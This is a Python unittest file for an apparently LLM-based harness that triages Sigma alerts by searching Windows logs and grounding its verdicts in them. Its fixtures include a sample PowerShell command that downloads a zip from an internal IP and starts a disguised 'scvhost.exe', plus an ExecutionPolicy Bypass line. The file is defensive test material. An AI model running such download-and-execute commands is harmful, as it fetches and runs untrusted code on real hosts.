import json
import sys
import unittest
from pathlib import Path


sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import sigma_investigation as harness


def alert():
    return {
        'alert_id': 'test-1',
        'as_of': '2025-01-06T10:15:00Z',
        'rule': {
            'id': 'example-rule', 'title': 'PowerShell bypass',
            'logsource': {'product': 'windows', 'category': 'process_creation'},
            'detection': {'selection': {'CommandLine|contains': '-ExecutionPolicy Bypass'},
                          'condition': 'selection'},
        },
        'event': {
            'index': harness.INDEX, 'id': 'event-1',
            'timestamp': '2025-01-06T10:15:00Z',
            'host': 'CLIENT2.breach.local',
            'fields': {'process.command_line': 'powershell -ExecutionPolicy Bypass'},
        },
        'matched_on': ['process.command_line'],
    }


class FakeMCP:
    instances = []

    def __init__(self):
        self.calls = []
        self.instances.append(self)

    def __enter__(self):
        return self

    def __exit__(self, *_):
        return None

    def ollama_tools(self):
        return [{'type': 'function', 'function': {'name': 'search',
                'parameters': {'type': 'object'}}}]

    def call(self, name, arguments):
        self.calls.append((name, arguments))
        return {'content': [{'type': 'text', 'text': 'Total results: 1, showing 1.'},
                            {'type': 'text', 'text': json.dumps([{
                                '@timestamp': '2025-01-06T10:15:00Z',
                                'host': {'name': 'CLIENT2.breach.local'},
                            }])}]}


def search_call(arguments=None):
    return {'function': {'name': 'search_logs', 'arguments': arguments or {
        'host': 'CLIENT2.breach.local', 'event_codes': ['1'], 'size': 3,
    }}}


def analysis_payload(decision='stop', verdict='inconclusive',
                     summary='증거 부족으로 판단 보류', findings=None,
                     next_question=''):
    return {
        'decision': decision,
        'verdict': verdict,
        'summary': summary,
        'findings': findings or [],
        'timeline': [],
        'investigation': '경보와 관련 로그를 확인했습니다.',
        'limitations': [],
        'recommendations': [],
        'next_question': next_question,
    }


class FailingMCP(FakeMCP):
    def call(self, name, arguments):
        self.calls.append((name, arguments))
        return {'isError': True, 'content': [{'type': 'text', 'text': 'search failed'}]}


class WrongEventMCP(FakeMCP):
    def call(self, name, arguments):
        self.calls.append((name, arguments))
        return {'content': [{'type': 'text', 'text': 'Total results: 0, showing 0.'},
                            {'type': 'text', 'text': '[]'}]}


class HarnessTests(unittest.TestCase):
    def setUp(self):
        FakeMCP.instances.clear()

    def test_three_model_tools_in_one_stage_count_as_one(self):
        states = {'planner': 0, 'analysis': 0}

        def chat(messages, **kwargs):
            if kwargs.get('tools') is not None:
                states['planner'] += 1
                return {'tool_calls': [search_call(), search_call(), search_call()]}
            if kwargs.get('json_schema') == harness.ANALYST_SCHEMA:
                states['analysis'] += 1
                decision = 'continue' if states['analysis'] == 1 else 'stop'
                return {'content': json.dumps(analysis_payload(
                    decision=decision, findings=['one fact'],
                    next_question='추가 피벗 확인' if decision == 'continue' else ''))}
            return {'content': json.dumps({'verdict': 'inconclusive', 'summary': '증거 부족',
                                           'evidence': [], 'limitations': []})}

        result = harness.investigate(alert(), mcp_factory=FakeMCP, chat_fn=chat)
        self.assertEqual(result['stages_used'], 2)
        self.assertEqual(len(FakeMCP.instances[0].calls), 5)
        self.assertEqual(states, {'planner': 1, 'analysis': 2})
        for _, arguments in FakeMCP.instances[0].calls:
            filters = arguments['query_body']['query']['bool']['filter']
            self.assertEqual(filters[0]['range']['@timestamp']['lte'], alert()['as_of'])

    def test_continuation_stops_after_ten_stages_then_tool_free_final(self):
        states = {'planner': 0, 'analysis': 0, 'final': 0}

        def chat(messages, **kwargs):
            if kwargs.get('tools') is not None:
                states['planner'] += 1
                return {'tool_calls': [search_call(), search_call()]}
            if kwargs.get('json_schema') == harness.ANALYST_SCHEMA:
                states['analysis'] += 1
                return {'content': json.dumps(analysis_payload(
                    decision='continue', next_question='next'))}
            states['final'] += 1
            self.assertNotIn('tools', kwargs)
            return {'content': json.dumps({'verdict': 'inconclusive', 'summary': '증거 부족',
                                           'evidence': [], 'limitations': []})}

        result = harness.investigate(alert(), mcp_factory=FakeMCP, chat_fn=chat)
        self.assertEqual(result['stages_used'], 10)
        self.assertEqual(result['stop_reason'], 'max_stages')
        self.assertEqual(len(FakeMCP.instances[0].calls), 20)
        self.assertEqual(states, {'planner': 9, 'analysis': 10, 'final': 0})

    def test_other_index_is_rejected_before_mcp_call(self):
        with self.assertRaises(ValueError):
            harness.guarded_search({'index': 'system_logs_labels',
                                    'query_body': {'query': {'match_all': {}}}},
                                   harness.utc_time(alert()['as_of'], 'as_of'))

    def test_script_query_is_rejected(self):
        with self.assertRaises(ValueError):
            harness.guarded_search({'index': harness.INDEX,
                                    'query_body': {'query': {'script': {'script': '1'}}}},
                                   harness.utc_time(alert()['as_of'], 'as_of'))

    def test_stringified_query_body_is_parsed_then_guarded(self):
        arguments = {'index': harness.INDEX,
                     'query_body': json.dumps({'size': 2, 'query': {'match_all': {}}})}
        guarded = harness.guarded_search(arguments,
                                         harness.utc_time(alert()['as_of'], 'as_of'))
        self.assertEqual(guarded['query_body']['size'], 2)
        self.assertEqual(guarded['query_body']['query']['bool']['filter'][0]
                         ['range']['@timestamp']['lte'], alert()['as_of'])

    def test_ip_alias_searches_source_or_destination(self):
        arguments = harness.search_logs_arguments({'equals': {'ip': '172.19.1.1'}}, alert())
        filters = arguments['query_body']['query']['bool']['must'][0]['bool']['filter']
        ip_filter = filters[-1]['bool']
        self.assertEqual(ip_filter['minimum_should_match'], 1)
        self.assertEqual(len(ip_filter['should']), 2)

    def test_no_successful_search_cannot_be_true_positive(self):
        def chat(messages, **kwargs):
            if kwargs.get('tools') is not None:
                return {'tool_calls': [search_call({'equals': {'not-allowed': 'x'}})]}
            if kwargs.get('json_schema') == harness.ANALYST_SCHEMA:
                return {'content': json.dumps(analysis_payload())}
            return {'content': json.dumps({'verdict': 'true_positive', 'summary': 'bad',
                                           'evidence': [], 'limitations': []})}

        FailingMCP.instances.clear()
        result = harness.investigate(alert(), mcp_factory=FailingMCP,
                                     chat_fn=chat, max_stages=2)
        self.assertEqual(result['stages_used'], 2)
        self.assertEqual(result['verdict'], 'inconclusive')
        self.assertEqual(len(FailingMCP.instances[0].calls), 2)

    def test_missing_alert_document_cannot_be_true_positive(self):
        def chat(messages, **kwargs):
            if kwargs.get('tools') is not None:
                return {'tool_calls': []}
            if kwargs.get('json_schema') == harness.ANALYST_SCHEMA:
                return {'content': json.dumps(analysis_payload())}
            return {'content': json.dumps({'verdict': 'true_positive', 'summary': 'bad',
                                           'evidence': [], 'limitations': []})}

        result = harness.investigate(alert(), mcp_factory=WrongEventMCP, chat_fn=chat)
        self.assertEqual(result['stages_used'], 1)
        self.assertEqual(result['verdict'], 'inconclusive')
        self.assertTrue(any('문서 ID' in item for item in result['limitations']))

    def test_future_cutoff_cannot_precede_alert(self):
        item = alert()
        item['as_of'] = '2025-01-06T10:14:59Z'
        with self.assertRaises(ValueError):
            harness.validate_alert(item)

    def test_custom_index_and_window_are_bounded_by_alert_scope(self):
        item = alert()
        item['event']['index'] = 'dedale-winlogbeat-final-set02'
        item['event']['timestamp'] = '2025-01-07T08:23:26.508Z'
        item['as_of'] = '2025-01-07T08:23:26.508Z'
        item['scope'] = {
            'window_start': '2025-01-07T08:00:00Z',
            'window_end': '2025-01-07T13:00:00Z',
        }
        harness.validate_alert(item)
        arguments = harness.search_logs_arguments({}, item)
        self.assertEqual(arguments['index'], 'dedale-winlogbeat-final-set02')
        bounds = arguments['query_body']['query']['bool']['filter'][0]['range']['@timestamp']
        self.assertEqual(bounds['gte'], '2025-01-07T08:00:00Z')
        self.assertEqual(harness.utc_time(bounds['lte'], 'lte'),
                         harness.utc_time(item['as_of'], 'as_of'))

    def test_bootstrap_uses_filename_and_ip_pivots_from_alert(self):
        item = alert()
        item['event']['fields']['message'] = (
            'Invoke-WebRequest http://172.19.1.1/a.zip -OutFile tmp.zip; '
            'Start-Process C:\\Users\\client2\\scvhost.exe')
        calls = harness.bootstrap_calls(
            item, harness.utc_time(item['as_of'], 'as_of'))
        arguments = [call['function']['arguments'] for call in calls]
        self.assertEqual(arguments[0]['document_id'], 'event-1')
        self.assertTrue(any(value.get('text') == 'scvhost.exe' for value in arguments))
        self.assertTrue(any(value.get('text') == 'tmp.zip' for value in arguments))
        self.assertTrue(any(value.get('equals') == {'ip': '172.19.1.1'}
                            for value in arguments))

    def test_process_tree_is_expanded_and_inventory_keeps_all_entities(self):
        item = alert()
        item['as_of'] = '2025-01-06T10:25:00Z'
        item['event']['fields']['process.entity_id'] = '{ROOT}'

        class TreeMCP(FakeMCP):
            def call(self, name, arguments):
                self.calls.append((name, arguments))
                query = json.dumps(arguments['query_body'], sort_keys=True)
                if '"ids"' in query:
                    events = [{
                        '_id': 'event-1', '@timestamp': '2025-01-06T10:15:00Z',
                        'host': {'name': 'CLIENT2.breach.local'},
                        'event': {'code': '1'},
                        'process': {'entity_id': '{ROOT}', 'name': 'cmd.exe'},
                    }]
                elif 'ROOT' in query:
                    events = [{
                        '_id': 'child-1', '@timestamp': '2025-01-06T10:15:01Z',
                        'host': {'name': 'CLIENT2.breach.local'},
                        'event': {'code': '1'},
                        'process': {'entity_id': '{CHILD}', 'name': 'py.exe',
                                    'parent': {'entity_id': '{ROOT}'}},
                    }]
                elif 'GRANDCHILD' in query:
                    events = []
                elif 'CHILD' in query:
                    events = [{
                        '_id': 'grandchild-1', '@timestamp': '2025-01-06T10:15:02Z',
                        'host': {'name': 'CLIENT2.breach.local'},
                        'event': {'code': '1'},
                        'process': {'entity_id': '{GRANDCHILD}', 'name': 'python.exe',
                                    'parent': {'entity_id': '{CHILD}'}},
                    }]
                else:
                    events = []
                return {'content': [
                    {'type': 'text', 'text': f'Total results: {len(events)}, showing {len(events)}.'},
                    {'type': 'text', 'text': json.dumps(events)},
                ]}

        def chat(messages, **kwargs):
            self.assertEqual(kwargs.get('json_schema'), harness.ANALYST_SCHEMA)
            return {'content': json.dumps(analysis_payload(
                verdict='true_positive', summary='프로세스 트리 악성 행위 확인'))}

        result = harness.investigate(item, mcp_factory=TreeMCP, chat_fn=chat)
        entities = {harness.normalized_entity((event.get('process') or {}).get('entity_id'))
                    for event in result['retrieved_processes']}
        self.assertTrue({'root', 'child', 'grandchild'} <= entities)
        self.assertEqual(result['tree_queries'], 3)

    def test_stopping_analysis_can_supply_report_without_second_model_call(self):
        states = {'analysis': 0, 'final': 0}

        def chat(messages, **kwargs):
            if kwargs.get('json_schema') == harness.ANALYST_SCHEMA:
                states['analysis'] += 1
                return {'content': json.dumps({
                    'decision': 'stop', 'verdict': 'true_positive',
                    'summary': '악성 행위 확인', 'findings': ['파일 생성 확인'],
                    'timeline': [], 'investigation': '피벗을 조회했다.',
                    'limitations': [],
                    'recommendations': ['호스트를 격리한다.', '범위를 확인한다.',
                                        'IOC를 반영한다.'], 'next_question': '',
                })}
            states['final'] += 1
            raise AssertionError('separate final call should be skipped')

        result = harness.investigate(alert(), mcp_factory=FakeMCP, chat_fn=chat)
        self.assertEqual(result['verdict'], 'true_positive')
        self.assertEqual(states, {'analysis': 1, 'final': 0})

    def test_invalid_json_retries_once_without_leaking_error_into_summary(self):
        states = {'analysis': 0}

        def chat(messages, **kwargs):
            if kwargs.get('json_schema') == harness.ANALYST_SCHEMA:
                states['analysis'] += 1
                if states['analysis'] == 1:
                    return {'content': '{"decision":"stop","summary":"잘린 응답"'}
                return {'content': json.dumps(analysis_payload(
                    verdict='true_positive',
                    summary='Run 키를 통한 지속성 확보 행위가 확인되었습니다.',
                    findings=['Run 키 변경 확인']))}
            raise AssertionError('unexpected model call')

        result = harness.investigate(alert(), mcp_factory=FakeMCP, chat_fn=chat)
        self.assertEqual(states['analysis'], 2)
        self.assertEqual(result['summary'], 'Run 키를 통한 지속성 확보 행위가 확인')
        self.assertEqual(result['analysis_errors'], [])
        self.assertNotIn('valid JSON', result['summary'])

    def test_two_invalid_responses_use_safe_summary_and_separate_error(self):
        def chat(messages, **kwargs):
            if kwargs.get('json_schema') == harness.ANALYST_SCHEMA:
                return {'content': 'not-json'}
            raise AssertionError('unexpected model call')

        result = harness.investigate(alert(), mcp_factory=FakeMCP,
                                     chat_fn=chat, max_stages=1)
        self.assertEqual(result['summary'], 'LLM 응답 형식 오류로 판단 보류')
        self.assertEqual(result['verdict'], 'inconclusive')
        self.assertEqual(result['analysis_errors'][0]['attempts'], 2)
        self.assertNotIn('valid JSON', result['summary'])

    def test_missing_network_event_prevents_download_success_claim(self):
        report = {'verdict': 'true_positive',
                  'summary': '악성 ZIP 다운로드와 실행이 확인되었습니다.',
                  'investigation': '다운로드 활동을 확인했습니다.',
                  'limitations': [], 'recommendations': ['파일을 격리 및 삭제한다.']}
        events = [
            {'event_index': 1, 'timestamp': '2025-01-06T10:01:13Z',
             'event_code': '11', 'file': {'name': 'tmp.zip'}},
            {'event_index': 2, 'timestamp': '2025-01-06T10:03:44Z',
             'event_code': '1', 'process': {'name': 'scvhost.exe'}},
        ]
        grounded = harness.enforce_grounded_report(report, events, alert())
        self.assertIn('다운로드 성공과 네트워크 통신 확인 불가',
                      grounded['summary'])
        self.assertNotIn('삭제', grounded['recommendations'][0])

    def test_fallback_timeline_uses_observed_event_order(self):
        events = [
            {'event_index': 1, 'timestamp': '2025-01-06T10:01:13Z',
             'event_code': '11', 'process': {'name': 'powershell.exe'},
             'file': {'name': 'tmp.zip'}},
            {'event_index': 2, 'timestamp': '2025-01-06T10:03:44Z',
             'event_code': '1', 'process': {'name': 'scvhost.exe'}},
        ]
        timeline = harness.fallback_timeline(events)
        self.assertEqual([item['event_index'] for item in timeline], [1, 2])
        self.assertIn('tmp.zip', timeline[0]['description'])
        self.assertIn('실행', timeline[1]['description'])

    def test_test_rule_name_is_not_allowed_as_false_positive_evidence(self):
        report = {
            'verdict': 'false_positive',
            'summary': 'synthetic smoke rule이므로 정상입니다.',
            'investigation': '합성 테스트 규칙을 확인했습니다.',
            'evidence': ['smoke-test 규칙 이름', '표준 Python 자식 프로세스'],
            'limitations': ['스모크 규칙의 한계', '스크립트 내용 미확인'],
            'recommendations': ['스모크 알림을 제외합니다.',
                                'Python 실행을 백리스트에 추가합니다.'],
        }
        events = [{'event_index': 1, 'timestamp': '2025-01-06T09:04:26Z',
                   'event_code': '1', 'process': {'name': 'python.exe'}}]
        grounded = harness.enforce_grounded_report(report, events, alert())
        self.assertNotIn('smoke', grounded['summary'].lower())
        self.assertEqual(grounded['evidence'], ['표준 Python 자식 프로세스'])
        self.assertIn('스크립트 내용 미확인', grounded['limitations'])
        self.assertFalse(any('스모크' in item for item in grounded['limitations']))
        self.assertEqual(len(grounded['recommendations']), 1)
        self.assertNotIn('백리스트', grounded['recommendations'][0])


if __name__ == '__main__':
    unittest.main()
